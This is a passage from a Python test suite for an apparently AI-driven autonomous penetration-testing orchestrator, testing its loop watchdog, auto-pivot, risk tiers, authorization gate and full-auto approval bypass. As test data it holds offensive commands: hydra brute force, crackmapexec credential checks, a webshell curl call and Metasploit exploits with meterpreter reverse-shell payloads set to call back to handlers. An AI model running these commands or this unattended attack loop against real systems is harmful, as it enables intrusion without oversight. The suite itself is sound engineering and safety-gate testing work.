"""Regression tests for agentic-loop reliability and exploitation capture.

These lock in the fixes that stop the autonomous loop from silently stalling:
  - empty / missing AI command  -> retry then visible halt (not a frozen session)
  - loop detection              -> auto-pivot marks the vector exhausted
  - stuck sessions              -> watchdog nudges then flags
  - strategist                  -> runs on stage change / bootstrap, not only every N
  - exploitation                -> privilege detection + evidence capture + dedup

Async orchestrator methods are driven with asyncio.run() inside sync test bodies
so the suite needs no pytest-asyncio plugin (matching the rest of the suite)."""

import asyncio
import contextlib
from unittest.mock import AsyncMock, MagicMock

from core.orchestrator import (
    _command_risk_level,
    _detect_exhausted_target,
    _detect_privilege_level,
    _route_msf_to_managed_handler,
)
from core.scanner import classify_os
from ai.connector import AIResponse
from tests._helpers import make_orch, make_session, svc


def _run(coro):
    return asyncio.run(coro)


@contextlib.contextmanager
def _no_sleep():
    """Temporarily neutralise asyncio.sleep so pauses don't slow the tests.
    Used instead of the pytest monkeypatch fixture so the dependency-free
    tests/run_tests.py runner (which calls tests with no args) also works."""
    _orig = asyncio.sleep
    asyncio.sleep = AsyncMock()
    try:
        yield
    finally:
        asyncio.sleep = _orig


def _loop_orch():
    """make_orch + the persistence/no-op wiring the loop-reliability methods read."""
    orch = make_orch()
    orch._save_ai_decision = lambda *a, **k: None
    orch._save_session_status = lambda *a, **k: None
    orch.add_evidence = lambda *a, **k: None
    orch._last_activity = {}
    orch._watchdog_nudges = {}
    orch._WATCHDOG_STALL = 100
    orch._WATCHDOG_STALL_IDLE = 100
    orch._WATCHDOG_MAX_NUDGES = 2
    return orch


# ── pure helpers ────────────────────────────────────────────────────────────

def test_detect_privilege_root():
    assert _detect_privilege_level("uid=0(root) gid=0(root)") == "root/SYSTEM"
    assert _detect_privilege_level("root@victim:~#") == "root/SYSTEM"
    assert _detect_privilege_level("nt authority\\system") == "root/SYSTEM"


def test_detect_privilege_user_vs_none():
    assert _detect_privilege_level("uid=33(www-data) gid=33") == "user"
    assert _detect_privilege_level("meterpreter session 1 opened") == "user"
    assert _detect_privilege_level("PORT   STATE SERVICE\n80/tcp open http") is None


def test_detect_exhausted_target_labels():
    assert _detect_exhausted_target(["smbclient -L //10.0.0.5"], "enumeration") == "smb:smbclient_enum"
    assert _detect_exhausted_target(["curl http://10.0.0.5:8080/manager/html"], "enumeration") == "tomcat:manager_creds"
    assert _detect_exhausted_target(["hydra -l root ssh://10.0.0.5"], "exploitation") == "ssh_bruteforce"
    # a looped SMB enumeration no longer blacklists the whole service
    assert _detect_exhausted_target(["crackmapexec smb 10.0.0.5 -u a -p b"], "enumeration") == "smb:nxc_auth"
    # falls back to a stage-scoped label when nothing recognised
    assert _detect_exhausted_target(["echo hi"], "enumeration") == "enumeration_exhausted"


# ── empty / no-response recovery ────────────────────────────────────────────

def test_empty_command_retries_then_halts():
    orch = _loop_orch()
    s = make_session(); s._MAX_EMPTY_RETRIES = 2
    orch.sessions[s.session_id] = s
    orch._analyze_with_ai = AsyncMock()  # capture retry calls, don't recurse

    # First few calls retry (re-invoke analysis with force_command)...
    _run(orch._handle_empty_command(s.session_id, "test"))
    _run(orch._handle_empty_command(s.session_id, "test"))
    assert orch._analyze_with_ai.await_count == 2
    # ...then the (MAX+1)th surfaces a visible halt instead of retrying again.
    _run(orch._handle_empty_command(s.session_id, "test"))
    assert s.status == "ready"
    assert s.ai_decisions and s.ai_decisions[-1]["context"] == "no_next_step"
    assert s._empty_response_count == 0  # reset after halt


def test_empty_command_force_flag_passed_on_retry():
    orch = _loop_orch()
    s = make_session(); orch.sessions[s.session_id] = s
    orch._analyze_with_ai = AsyncMock()
    _run(orch._handle_empty_command(s.session_id, "test"))
    # retry must request a forced concrete command
    _, kwargs = orch._analyze_with_ai.call_args
    assert kwargs.get("force_command") is True


# ── auto-pivot ──────────────────────────────────────────────────────────────

def test_auto_pivot_marks_exhausted_and_continues():
    orch = _loop_orch()
    s = make_session(); orch.sessions[s.session_id] = s
    s.current_stage = "enumeration"
    s.commands_executed = [{"command": "smbclient -L //10.0.0.5", "output": ""}]
    orch._analyze_with_ai = AsyncMock()
    with _no_sleep():  # skip the 3s pause
        _run(orch._auto_pivot(s.session_id, "loop detected"))
    assert "smb:smbclient_enum" in s.exhausted_services
    assert s.ai_decisions[-1]["context"] == "auto_pivot"
    assert s.auto_depth_counter == 0
    orch._analyze_with_ai.assert_awaited()


def test_auto_pivot_limit_halts():
    orch = _loop_orch()
    s = make_session(); orch.sessions[s.session_id] = s
    s._MAX_AUTO_PIVOTS = 1
    s._auto_pivot_count = 1  # already at cap
    orch._analyze_with_ai = AsyncMock()
    with _no_sleep():
        _run(orch._auto_pivot(s.session_id, "loop detected"))
    assert s.status == "needs_operator"
    assert s.ai_decisions[-1]["context"] == "needs_operator"
    orch._analyze_with_ai.assert_not_awaited()  # halted, did not continue


def test_execution_gate_requires_authorization_and_allowlist():
    orch = _loop_orch()
    s = make_session(authorization_confirmed=True)
    orch.sessions[s.session_id] = s

    assert orch.validate_command(s.session_id, "nmap -sV 10.0.0.5") is None
    assert orch.validate_command(
        s.session_id, "definitely_not_a_tool --pwn"
    ) is not None
    # Only an explicitly approved command may use the manual escape hatch.
    assert orch.validate_command(
        s.session_id, "definitely_not_a_tool --pwn", "approved"
    ) is None

    s.authorization_confirmed = False
    assert orch.validate_command(s.session_id, "nmap -sV 10.0.0.5") is not None


def test_deterministic_playbook_step_is_rendered_and_dispatched():
    orch = _loop_orch()
    s = make_session(authorization_confirmed=True)
    s.discovered_services = [svc(80, "http")]
    s.current_stage = "enumeration"
    s.auto_approve = True
    orch.sessions[s.session_id] = s
    orch._ensure_coverage(s)

    step, command = orch._next_deterministic_step(s)
    assert step.id == "http.whatweb"
    assert command == "whatweb -a 3 http://10.0.0.5:80"

    async def scenario():
        orch.execute_command = AsyncMock()
        assert orch._dispatch_deterministic_step(s) is True
        await asyncio.sleep(0)
        orch.execute_command.assert_awaited_once_with(
            s.session_id, command, execution_mode="playbook"
        )

    _run(scenario())


def test_vulnerability_port_scans_run_in_parallel():
    orch = _loop_orch()
    s = make_session(authorization_confirmed=True)
    s.discovered_hosts = [{
        "ip": "10.0.0.5",
        "ports": [{"port": port, "state": "open"} for port in (22, 80, 443)],
    }]
    s.discovered_services = [svc(port, "unknown") for port in (22, 80, 443)]
    orch.sessions[s.session_id] = s
    orch._scan_already_done = lambda sid, marker: False
    orch._save_scan_results = lambda *a, **k: None

    class FakeScanner:
        def __init__(self):
            self.active = 0
            self.maximum = 0

        async def perform_vulnerability_scan_port(self, target, port):
            self.active += 1
            self.maximum = max(self.maximum, self.active)
            await asyncio.sleep(0.01)
            self.active -= 1
            return {"success": True, "vulnerabilities": []}

    fake = FakeScanner()
    orch.scanner = fake
    _run(orch._run_vulnerability_analysis(s.session_id))
    assert fake.maximum > 1


# ── watchdog ────────────────────────────────────────────────────────────────

def test_watchdog_nudges_stalled_session():
    orch = _loop_orch()
    s = make_session(); s.status = "executing"
    orch.sessions[s.session_id] = s
    orch._analyze_with_ai = AsyncMock()
    # Arm a stale timestamp well past the stall threshold.
    orch._last_activity[s.session_id] = -10_000

    _run(orch._watchdog_tick())
    assert orch._watchdog_nudges[s.session_id] == 1
    assert s.status == "analyzing"  # nudged back into motion


def test_watchdog_flags_after_max_nudges():
    orch = _loop_orch()
    s = make_session(); s.status = "analyzing"
    orch.sessions[s.session_id] = s
    orch._analyze_with_ai = AsyncMock()
    orch._watchdog_nudges[s.session_id] = orch._WATCHDOG_MAX_NUDGES
    orch._last_activity[s.session_id] = -10_000

    _run(orch._watchdog_tick())
    assert s.status == "ready"
    assert s.ai_decisions[-1]["context"] == "watchdog_stalled"


def test_watchdog_revives_idle_ready_session():
    # A 'ready' session with no pending approval that has gone idle must be
    # revived (FULL_AUTO sessions should never rest at ready).
    orch = _loop_orch()
    s = make_session(); s.status = "ready"
    orch.sessions[s.session_id] = s
    orch.pending_commands = {}
    orch._analyze_with_ai = AsyncMock()
    orch._last_activity[s.session_id] = -10_000
    _run(orch._watchdog_tick())
    assert orch._watchdog_nudges[s.session_id] == 1
    assert s.status == "analyzing"


def test_bound_session_memory_caps_unbounded_logs():
    """MEMORY regression: ai_decisions has ~20 separate .append() call sites and
    none of them trim, so a long-running (especially Fully Autonomous,
    unattended) session grows these lists without limit. _bound_session_memory
    is the single centralized trim, run every watchdog tick, that caps them."""
    orch = _loop_orch()
    s = make_session()
    orch.sessions[s.session_id] = s
    s.ai_decisions = [{"i": i} for i in range(1000)]
    s.evidence = [{"i": i} for i in range(1000)]
    s.scan_results = [{"i": i} for i in range(1000)]
    s.episode_summaries = [f"e{i}" for i in range(1000)]
    s.commands_executed = [{"i": i} for i in range(1000)]

    orch._bound_session_memory(s)

    assert len(s.ai_decisions) == 400 and s.ai_decisions[-1] == {"i": 999}
    assert len(s.evidence) == 400
    assert len(s.scan_results) == 150
    assert len(s.episode_summaries) == 100
    assert len(s.commands_executed) == 500

    # Under the cap: left untouched (no needless copying/mutation every tick).
    s.ai_decisions = [{"i": 1}]
    orch._bound_session_memory(s)
    assert s.ai_decisions == [{"i": 1}]


def test_watchdog_tick_bounds_memory_for_every_session():
    """The trim must actually run as part of the watchdog's per-tick sweep, not
    just be reachable as a standalone method."""
    orch = _loop_orch()
    s = make_session()
    s.status = "completed"  # not revivable, but still must get trimmed
    orch.sessions[s.session_id] = s
    s.ai_decisions = [{"i": i} for i in range(1000)]
    _run(orch._watchdog_tick())
    assert len(s.ai_decisions) == 400


def test_watchdog_skips_ready_with_pending_approval():
    # A 'ready' session waiting for the operator to approve a command is NOT
    # stuck — the watchdog must leave it alone.
    orch = _loop_orch()
    s = make_session(); s.status = "ready"
    orch.sessions[s.session_id] = s
    orch.pending_commands = {
        "c1": {"session_id": s.session_id, "status": "pending"}
    }
    orch._analyze_with_ai = AsyncMock()
    orch._last_activity[s.session_id] = -10_000
    _run(orch._watchdog_tick())
    assert s.session_id not in orch._watchdog_nudges
    assert s.status == "ready"


def test_watchdog_ignores_completed_sessions():
    orch = _loop_orch()
    s = make_session(); s.status = "completed"
    orch.sessions[s.session_id] = s
    orch._last_activity[s.session_id] = -10_000
    _run(orch._watchdog_tick())
    assert s.session_id not in orch._watchdog_nudges
    assert not any(d.get("context") == "watchdog_stalled" for d in s.ai_decisions)


# ── strategist trigger ──────────────────────────────────────────────────────

def test_strategist_runs_on_stage_change():
    orch = _loop_orch()
    s = make_session(); orch.sessions[s.session_id] = s
    s.strategic_plan = [{"step": "x", "status": "pending"}]  # plan exists
    s._last_strategist_stage = "reconnaissance"
    s.current_stage = "enumeration"                          # advanced
    s._planner_cmd_count = 0
    orch._run_strategist = AsyncMock()

    _run(orch._maybe_run_strategist(s.session_id))
    orch._run_strategist.assert_awaited()
    assert s._last_strategist_stage == "enumeration"


def test_strategist_bootstraps_when_no_plan():
    orch = _loop_orch()
    s = make_session(); orch.sessions[s.session_id] = s
    s.strategic_plan = []                 # no plan yet
    s._last_strategist_stage = s.current_stage
    orch._run_strategist = AsyncMock()

    _run(orch._maybe_run_strategist(s.session_id))
    orch._run_strategist.assert_awaited()  # ran after first command, not at #5


def test_strategist_skips_when_nothing_changed():
    orch = _loop_orch()
    s = make_session(); orch.sessions[s.session_id] = s
    s.strategic_plan = [{"step": "x", "status": "pending"}]
    s._last_strategist_stage = s.current_stage
    s._planner_cmd_count = 0
    orch._run_strategist = AsyncMock()

    _run(orch._maybe_run_strategist(s.session_id))  # count -> 1, below interval
    orch._run_strategist.assert_not_awaited()


# ── exploitation evidence capture ───────────────────────────────────────────

def test_settle_captures_compromise_evidence():
    orch = _loop_orch()
    s = make_session(services=[svc(445, "smb")])
    orch.sessions[s.session_id] = s
    out = "Pwn3d! uid=0(root) gid=0(root)"
    orch._settle_service_states(s, "crackmapexec smb 10.0.0.5 -u a -p b", out, success=True)
    assert len(s.compromise_evidence) == 1
    ev = s.compromise_evidence[0]
    assert ev["privilege"] == "root/SYSTEM"
    assert ev["service"] == "smb"


def test_compromise_evidence_deduped():
    orch = _loop_orch()
    s = make_session(services=[svc(445, "smb")])
    orch.sessions[s.session_id] = s
    out = "uid=0(root)"
    orch._settle_service_states(s, "cmd1", out, success=True)
    orch._settle_service_states(s, "cmd2", out, success=True)  # same svc+priv
    assert len(s.compromise_evidence) == 1  # deduped


def test_no_evidence_without_signal():
    orch = _loop_orch()
    s = make_session(services=[svc(80, "http")])
    orch.sessions[s.session_id] = s
    orch._settle_service_states(s, "whatweb http://10.0.0.5", "Apache 2.4 detected", success=True)
    assert s.compromise_evidence == []


def test_compromise_context_block_tells_ai_to_pivot():
    orch = _loop_orch()
    s = make_session(services=[svc(445, "smb")])
    s.compromise_evidence = [{
        "service": "smb", "port": 445, "host": "10.0.0.5",
        "privilege": "root/SYSTEM", "command": "cme smb", "signal": "uid=0",
    }]
    block = orch._compromise_context_block(s)
    assert "CONFIRMED COMPROMISES" in block
    assert "post-exploitation" in block.lower()
    # empty when nothing proven
    assert orch._compromise_context_block(make_session()) == ""


# ── auto-handler for autonomous exploitation ────────────────────────────────

def test_guess_default_payload_windows_vs_linux():
    orch = _loop_orch()
    win = make_session(services=[svc(445, "microsoft-ds"), svc(3389, "ms-wbt-server")])
    lin = make_session(services=[svc(22, "ssh"), svc(80, "http")])
    assert "windows" in orch._guess_default_payload(win)
    assert "linux" in orch._guess_default_payload(lin)

    x86 = make_session(services=[svc(21, "ftp", version="vsftpd")])
    x86.discovered_hosts = [{
        "ip": x86.target_ip,
        "os_family": "linux",
        "os_confidence": 0.9,
        "architecture": "x86",
        "ports": [],
    }]
    assert orch._guess_default_payload(x86) == "linux/x86/meterpreter/reverse_tcp"


def test_os_classifier_does_not_call_samba_windows():
    result = classify_os("", [
        {"port": 22, "service": "ssh", "version": "OpenSSH 7.2"},
        {"port": 80, "service": "http", "version": "Apache httpd"},
        {"port": 445, "service": "microsoft-ds", "version": "Samba"},
    ])
    assert result["os_family"] == "linux"
    assert result["os_confidence"] >= 0.7


def test_os_classifier_prefers_explicit_windows_fingerprint():
    result = classify_os("Microsoft Windows Server 2012 (96%)", [
        {"port": 445, "service": "microsoft-ds", "version": "Microsoft Windows"},
        {"port": 3389, "service": "ms-wbt-server", "version": "Microsoft Terminal Services"},
    ])
    assert result["os_family"] == "windows"
    assert result["os_confidence"] >= 0.9


def test_target_tool_risk_normalization_and_http_failure():
    orch = _loop_orch()
    assert _command_risk_level("curl -s http://10.0.0.5/shell.php?cmd=id", "high") == "medium"
    assert _command_risk_level("msfconsole -q -x 'use exploit/x; run'", "high") == "medium"
    assert _command_risk_level("sudo -l", "high") == "high"
    # netexec/crackmapexec: a routine single-credential check is medium-tier
    # like curl/msf, even when the model over-classified it as high. A
    # wordlist-based spray (the system prompt's own HIGH example) is left high.
    assert _command_risk_level("crackmapexec smb 10.0.0.5 -u admin -p Pw0rd!", "high") == "medium"
    assert _command_risk_level("nxc winrm 10.0.0.5 -u admin -p Pw0rd! --shares", "high") == "medium"
    assert _command_risk_level("netexec smb 10.0.0.5 -u admin -p Pw0rd!", "high") == "medium"
    assert _command_risk_level(
        "crackmapexec smb 10.0.0.5 -u users.txt -p /usr/share/wordlists/rockyou.txt --no-bruteforce",
        "high",
    ) == "high"
    assert orch._target_response_error(
        "curl -s -w 'HTTP_CODE:%{http_code}' http://10.0.0.5/shell.php",
        "HTTP_CODE:404",
    ) == "target returned HTTP 404; requested endpoint/action was not successful"


def test_msf_exploit_routes_to_persistent_handler():
    s = make_session()
    s.exploit_lhost = "192.168.100.198"
    s.exploit_lport = 4444
    s.exploit_payload = "windows/x64/meterpreter/reverse_tcp"
    command = (
        'msfconsole -q -x "use exploit/windows/smb/example; '
        'set LHOST 192.168.100.50; set LPORT 5555; exploit -z"'
    )
    routed = _route_msf_to_managed_handler(command, s)
    assert "set PAYLOAD windows/x64/meterpreter/reverse_tcp" in routed
    assert "set LHOST 192.168.100.198" in routed
    assert "set LPORT 4444" in routed
    assert "set DisablePayloadHandler true; exploit -z" in routed
    already_disabled = _route_msf_to_managed_handler(
        'msfconsole -q -x "use exploit/windows/smb/example; '
        'set DisablePayloadHandler true; exploit -z"',
        s,
    )
    assert "set PAYLOAD windows/x64/meterpreter/reverse_tcp" in already_disabled
    assert "set LHOST 192.168.100.198" in already_disabled
    assert "set LPORT 4444" in already_disabled
    assert already_disabled.count("set DisablePayloadHandler true") == 1
    assert _route_msf_to_managed_handler("msfconsole -q -x 'use multi/handler; run'", s) == (
        "msfconsole -q -x 'use multi/handler; run'"
    )


def test_msf_exploit_is_not_routed_without_complete_handler_config():
    s = make_session()
    s.exploit_lhost = "192.168.100.198"
    command = 'msfconsole -q -x "use exploit/windows/smb/example; exploit -z"'
    assert _route_msf_to_managed_handler(command, s) == command


def test_coverage_is_scoped_to_referenced_host_and_port():
    orch = _loop_orch()
    s = make_session(services=[
        svc(445, "microsoft-ds", host="10.0.0.5"),
        svc(445, "microsoft-ds", host="10.0.0.6"),
    ])
    orch.sessions[s.session_id] = s
    orch._ensure_coverage(s)
    orch._update_coverage_from_command(
        s, "nmap -p445 --script smb-protocols 10.0.0.5",
        success=True,
    )
    assert s.service_coverage["10.0.0.5:445"]["steps"]["smb.protocols"] == "done"
    assert s.service_coverage["10.0.0.6:445"]["steps"]["smb.protocols"] == "pending"


def test_cidr_os_summary_does_not_use_first_host():
    orch = _loop_orch()
    s = make_session(ip="10.0.0.0/24")
    s.discovered_hosts = [
        {"ip": "10.0.0.5", "os_family": "linux", "os_confidence": 0.9,
         "architecture": "x64", "architecture_confidence": 0.9, "ports": []},
        {"ip": "10.0.0.6", "os_family": "windows", "os_confidence": 0.9,
         "architecture": "x64", "architecture_confidence": 0.9, "ports": []},
    ]
    orch._refresh_target_os(s)
    assert s.target_os == "mixed"
    assert set(s.host_states) == {"10.0.0.5", "10.0.0.6"}


def test_ai_managed_shell_action_uses_shell_channel():
    orch = _loop_orch()
    s = make_session(authorization_confirmed=True)
    orch.sessions[s.session_id] = s
    orch.run_shell_command = AsyncMock(return_value="uid=33(www-data) gid=33")
    response = AIResponse(
        reasoning="enumerate the foothold",
        suggested_command="id",
        risk_level="medium",
        confidence=0.9,
        attack_phase="post_exploitation",
        execution_channel="managed_shell",
        handler_id="h1",
        msf_id=1,
    )
    _run(orch._execute_ai_response(s.session_id, response))
    orch.run_shell_command.assert_awaited_once_with(
        s.session_id, "h1", 1, "id", trigger_analysis=True
    )


def test_ensure_handler_starts_once_and_records_config():
    orch = _loop_orch()
    s = make_session(services=[svc(445, "microsoft-ds")])
    orch.sessions[s.session_id] = s
    orch.db_path = ":memory:"  # persistence writes are best-effort/no-op here

    # Fake ShellManager whose start_handler returns a handler-like object.
    fake_handler = MagicMock()
    fake_handler.handler_id = "h1"
    fake_handler.status = "listening"
    fake_handler.started_at = "t0"
    fake_handler.info = {"handler_id": "h1"}
    fake_mgr = MagicMock()
    fake_mgr.start_handler = AsyncMock(return_value=fake_handler)
    orch._get_shell_manager = lambda sid: fake_mgr

    _run(orch._ensure_exploitation_handler(s.session_id))
    assert s._auto_handler_started is True
    assert s.exploit_lhost and s.exploit_lport and s.exploit_payload
    assert s.ai_decisions[-1]["context"] == "handler_started"
    fake_mgr.start_handler.assert_awaited_once()

    # Second call is idempotent — no second handler.
    _run(orch._ensure_exploitation_handler(s.session_id))
    fake_mgr.start_handler.assert_awaited_once()


def test_handler_context_block_directs_payload_delivery():
    orch = _loop_orch()
    s = make_session()
    assert orch._handler_context_block(s) == ""  # nothing until handler is up
    s.exploit_lhost = "10.10.14.9"
    s.exploit_lport = 4444
    s.exploit_payload = "windows/x64/meterpreter/reverse_tcp"
    block = orch._handler_context_block(s)
    assert "10.10.14.9" in block and "4444" in block
    assert "do NOT" in block.lower() or "do not" in block.lower()
    assert "shells tab" in block.lower()


def test_persist_shell_session_logs_caught_shell_decision():
    orch = _loop_orch()
    s = make_session()
    orch.sessions[s.session_id] = s
    orch.db_path = ":memory:"
    info = {"shell_id": "abc", "msf_id": 1, "type": "meterpreter",
            "target_ip": "10.0.0.5", "status": "open", "opened_at": "t0"}
    orch._persist_shell_session(s.session_id, "h1", info)
    assert s.ai_decisions[-1]["context"] == "shell_caught"
    assert len(s.compromise_evidence) == 1
    assert s.compromise_evidence[0]["signal"] == "managed-session-opened"


# ── episode summary (regressions) ───────────────────────────────────────────

def test_full_auto_critique_reject_no_unbound_error():
    """Regression: in FULL_AUTO_MODE a critique-rejected high-risk command hit
    `elif not _queued_already` while _queued_already was never assigned →
    UnboundLocalError failed the whole loop turn ('Agentic loop error')."""
    import core.orchestrator as orch_mod
    orch = _loop_orch()
    orch._full_auto_active = lambda session: True
    s = make_session(services=[svc(80, "http")])
    orch.sessions[s.session_id] = s
    s.status = "executing"

    hi = AIResponse(reasoning="risky", suggested_command="hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.5",
                    risk_level="high", confidence=0.9, attack_phase="exploitation")
    orch.ai_connector.ask_ai_async = AsyncMock(return_value=hi)
    orch._build_ai_memory = MagicMock(return_value="")
    orch._plan_context_block = MagicMock(return_value="")
    orch._get_relevant_threat_intel_context = MagicMock(return_value="")
    orch._auto_parse_tool_output = MagicMock()
    orch._vet_command = AsyncMock(return_value={"verdict": "reject", "reason": "bogus"})
    queued = []
    orch.queue_for_approval = lambda sid, cmd: queued.append(cmd)

    _orig = orch_mod.FULL_AUTO_MODE
    orch_mod.FULL_AUTO_MODE = True
    try:
        _run(orch._process_command_output(s.session_id, "prev cmd", "some output", None))
    finally:
        orch_mod.FULL_AUTO_MODE = _orig

    # No exception, and the rejected command was routed to approval exactly once.
    assert queued == ["hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.5"]
    assert not any(d.get("context") == "loop_error" for d in s.ai_decisions)


def test_full_auto_critique_unavailable_routes_to_manual_approval():
    """SECURITY regression: if the verifier is unavailable (critic outage,
    timeout, malformed result) for a HIGH-risk command in FULL_AUTO_MODE, the
    command must be routed to manual approval — exactly like an explicit
    reject — and must NEVER auto-execute."""
    import core.orchestrator as orch_mod
    orch = _loop_orch()
    orch._full_auto_active = lambda session: True
    s = make_session(services=[svc(80, "http")])
    orch.sessions[s.session_id] = s
    s.status = "executing"

    hi = AIResponse(reasoning="risky", suggested_command="hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.5",
                    risk_level="high", confidence=0.9, attack_phase="exploitation")
    orch.ai_connector.ask_ai_async = AsyncMock(return_value=hi)
    orch._build_ai_memory = MagicMock(return_value="")
    orch._plan_context_block = MagicMock(return_value="")
    orch._get_relevant_threat_intel_context = MagicMock(return_value="")
    orch._auto_parse_tool_output = MagicMock()
    orch._vet_command = AsyncMock(return_value={
        "verdict": "unavailable", "command": "hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.5",
        "reason": "critique error: timeout",
    })
    queued = []
    orch.queue_for_approval = lambda sid, cmd: queued.append(cmd)

    _orig = orch_mod.FULL_AUTO_MODE
    orch_mod.FULL_AUTO_MODE = True
    try:
        _run(orch._process_command_output(s.session_id, "prev cmd", "some output", None))
    finally:
        orch_mod.FULL_AUTO_MODE = _orig

    # Never auto-executed: routed to manual approval exactly once instead.
    assert queued == ["hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.5"]
    assert any(d.get("context") == "self_critique_unavailable" for d in s.ai_decisions)


def test_full_auto_depth_forces_replan_without_manual_approval():
    import core.orchestrator as orch_mod
    orch = _loop_orch()
    orch._full_auto_active = lambda session: True
    s = make_session(authorization_confirmed=True)
    s.status = "executing"
    s.max_auto_depth = 1
    s.auto_depth_counter = 1
    orch.sessions[s.session_id] = s
    response = AIResponse(
        reasoning="routine next step", suggested_command="nmap -sV 10.0.0.5",
        risk_level="low", confidence=0.9, attack_phase="enumeration",
    )
    orch.ai_connector.ask_ai_async = AsyncMock(return_value=response)
    orch._vet_command = AsyncMock()
    orch._analyze_with_ai = AsyncMock()
    orch._track_task = lambda sid, coro, label: asyncio.create_task(coro)
    original = orch_mod.FULL_AUTO_MODE
    orch_mod.FULL_AUTO_MODE = True
    try:
        async def scenario():
            await orch._process_command_output(s.session_id, "previous", "clean output")
            await asyncio.sleep(0)
        _run(scenario())
    finally:
        orch_mod.FULL_AUTO_MODE = original
    assert s.ai_decisions[-1]["context"] == "auto_depth_replan"
    assert s.auto_depth_counter == 0
    orch._analyze_with_ai.assert_awaited_once()


def test_session_full_auto_bypasses_approval_without_global_flag():
    """Per-session Fully Autonomous mode (session.full_auto) must behave exactly
    like the global FULL_AUTO_MODE for that one session, without the operator
    having to flip the global env-driven flag for every other session too.
    Mirrors test_full_auto_depth_forces_replan_without_manual_approval but
    drives the same auto-depth-replan path from session.full_auto instead."""
    import core.orchestrator as orch_mod
    orch = _loop_orch()
    orch._full_auto_active = lambda session: True
    s = make_session(authorization_confirmed=True, full_auto=True)
    s.status = "executing"
    s.max_auto_depth = 1
    s.auto_depth_counter = 1
    orch.sessions[s.session_id] = s
    response = AIResponse(
        reasoning="routine next step", suggested_command="nmap -sV 10.0.0.5",
        risk_level="low", confidence=0.9, attack_phase="enumeration",
    )
    orch.ai_connector.ask_ai_async = AsyncMock(return_value=response)
    orch._vet_command = AsyncMock()
    orch._analyze_with_ai = AsyncMock()
    orch._track_task = lambda sid, coro, label: asyncio.create_task(coro)
    original = orch_mod.FULL_AUTO_MODE
    orch_mod.FULL_AUTO_MODE = False  # global flag stays OFF — only the session opted in
    try:
        async def scenario():
            await orch._process_command_output(s.session_id, "previous", "clean output")
            await asyncio.sleep(0)
        _run(scenario())
    finally:
        orch_mod.FULL_AUTO_MODE = original
    assert s.ai_decisions[-1]["context"] == "auto_depth_replan"
    assert s.auto_depth_counter == 0
    orch._analyze_with_ai.assert_awaited_once()


def test_set_session_full_auto_toggles_and_persists():
    """set_session_full_auto() is the API-facing per-session toggle for an
    already-running session (unlike auto_approve, full_auto must be flippable
    mid-engagement, not only at session creation)."""
    orch = make_orch()
    s = make_session()
    orch.sessions[s.session_id] = s
    assert s.full_auto is False

    fake_cursor = MagicMock()
    fake_conn = MagicMock()
    fake_conn.cursor.return_value = fake_cursor
    orch._db_connect = MagicMock(return_value=fake_conn)
    orch._full_auto_block_reason = lambda session: None

    ok = orch.set_session_full_auto(s.session_id, True)
    assert ok is True
    assert s.full_auto is True
    fake_cursor.execute.assert_called_once()
    assert "full_auto_mode" in fake_cursor.execute.call_args[0][0]

    assert orch.set_session_full_auto("no-such-session", True) is False


def test_queue_ai_response_discards_unqueueable_command_without_crashing():
    """ROBUSTNESS regression: when a proposed command fails the execution gate
    even under execution_mode="approved" (e.g. it's an interactive-only
    invocation), queue_for_approval() raises ValueError. _queue_ai_response()
    must swallow that instead of letting it propagate — otherwise it bubbles up
    through _process_command_output()'s generic exception handler and pauses
    the WHOLE session behind a fatal 'Agentic loop error' banner requiring a
    manual Resume click, for a command that could never have been approved
    anyway (approving it would hit the identical gate rejection)."""
    orch = make_orch()
    s = make_session()
    orch.sessions[s.session_id] = s

    def _raise(*a, **k):
        raise ValueError('Command rejected: You must use non-interactive mode (e.g., python -c "...")')
    orch.queue_for_approval = _raise

    response = AIResponse(
        reasoning="bad", suggested_command="python3 /tmp/x.py",
        risk_level="medium", confidence=0.5, attack_phase="exploitation",
    )
    result = orch._queue_ai_response(s.session_id, response)

    assert result == ""
    assert s.ai_decisions[-1]["context"] == "command_gate_rejected"
    assert "python3 /tmp/x.py" in s.ai_decisions[-1]["suggested_command"]


def test_operator_instruction_injected_into_context():
    orch = _loop_orch()
    s = make_session()
    orch.sessions[s.session_id] = s
    assert orch._operator_context_block(s) == ""  # none yet
    res = orch.add_operator_instruction(s.session_id, "Focus on GlassFish 4848; skip SMB")
    assert res["status"] == "success"
    assert "Focus on GlassFish" in s.operator_instructions[-1]
    block = orch._operator_context_block(s)
    assert "OPERATOR INSTRUCTIONS" in block
    assert "GlassFish" in block
    # logged as a decision so it persists + shows in the timeline
    assert s.ai_decisions[-1]["context"] == "operator_instruction"


def test_operator_instruction_rejects_empty():
    orch = _loop_orch()
    s = make_session(); orch.sessions[s.session_id] = s
    assert orch.add_operator_instruction(s.session_id, "   ")["status"] == "error"
    assert s.operator_instructions == []


def test_answer_operator_question_uses_state():
    orch = _loop_orch()
    s = make_session(services=[svc(4848, "glassfish")])
    orch.sessions[s.session_id] = s
    orch.ai_connector.ask_raw_async = AsyncMock(
        return_value={"answer": "Found GlassFish on 4848; trying default creds next."}
    )
    res = _run(orch.answer_operator_question(s.session_id, "what have you found?"))
    assert res["status"] == "success"
    assert "GlassFish" in res["answer"]
    # the state summary must have been passed to the model
    _, kwargs = orch.ai_connector.ask_raw_async.call_args
    args = orch.ai_connector.ask_raw_async.call_args[0]
    assert any("glassfish" in str(a).lower() for a in args)


def test_coverage_engine_wiring_when_enabled():
    """With COVERAGE_ENGINE on, the orchestrator seeds per-service coverage,
    marks steps from executed commands, renders the methodology block, and
    derives progress from coverage."""
    import core.orchestrator as orch_mod
    orch = _loop_orch()
    s = make_session(services=[svc(445, "smb", host="10.0.0.5")])
    s.discovered_services = [{"service": "smb", "port": 445, "host": "10.0.0.5"}]
    orch.sessions[s.session_id] = s

    _orig = orch_mod.COVERAGE_ENGINE
    orch_mod.COVERAGE_ENGINE = True
    try:
        orch._ensure_coverage(s)
        assert "10.0.0.5:445" in s.service_coverage
        block = orch._coverage_context_block(s)
        assert "METHODOLOGY COVERAGE" in block and "pending" in block

        orch._update_coverage_from_command(s, "enum4linux-ng -A 10.0.0.5")
        cov = s.service_coverage["10.0.0.5:445"]
        assert cov["steps"]["smb.enum4linux"] == "done"

        orch._recompute_coverage_progress(s)
        assert 0.0 <= s.objective_progress <= 1.0
        # one service, not fully covered, no foothold -> not complete
        assert s.objective_complete is False
    finally:
